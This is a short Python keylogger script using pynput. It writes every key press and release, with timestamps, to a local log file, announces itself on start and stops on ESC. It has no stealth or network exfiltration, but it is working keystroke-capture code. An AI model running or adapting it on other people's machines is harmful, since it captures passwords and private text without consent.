from pynput import keyboard
from datetime import datetime
import os

# Log file name
LOG_FILE = "keystroke_log.txt"

# Create log file if not exists
if not os.path.exists(LOG_FILE):
    with open(LOG_FILE, "w") as f:
        f.write("------ Keystroke Logging Started ------\n")

# Function to format special keys
def format_key(key):
    if key == keyboard.Key.space:
        return "SPACE"
    elif key == keyboard.Key.enter:
        return "ENTER"
    elif key == keyboard.Key.tab:
        return "TAB"
    elif key == keyboard.Key.backspace:
        return "BACKSPACE"
    elif key == keyboard.Key.shift or key == keyboard.Key.shift_l or key == keyboard.Key.shift_r:
        return "SHIFT"
    elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
        return "CTRL"
    elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
        return "ALT"
    else:
        return str(key)

# Function called when key is pressed
def on_press(key):
    time_stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    try:
        key_data = key.char
    except AttributeError:
        key_data = format_key(key)

    with open(LOG_FILE, "a") as log:
        log.write(f"[{time_stamp}] Key Pressed: {key_data}\n")

# Function called when key is released
def on_release(key):
    time_stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    with open(LOG_FILE, "a") as log:
        log.write(f"[{time_stamp}] Key Released: {key}\n")

    # Stop listener when ESC key is pressed
    if key == keyboard.Key.esc:
        with open(LOG_FILE, "a") as log:
            log.write("------ Keystroke Logging Stopped ------\n")
        return False
# Main function
def start_keylogger():
    start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(LOG_FILE, "a") as log:
        log.write(f"\nLogging Started At: {start_time}\n")
    print("Keystroke logging started... Press ESC to stop.")

    # Start keyboard listener
    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    ) as listener:
        listener.join()
        
# Program execution
if __name__ == "__main__":
    start_keylogger()
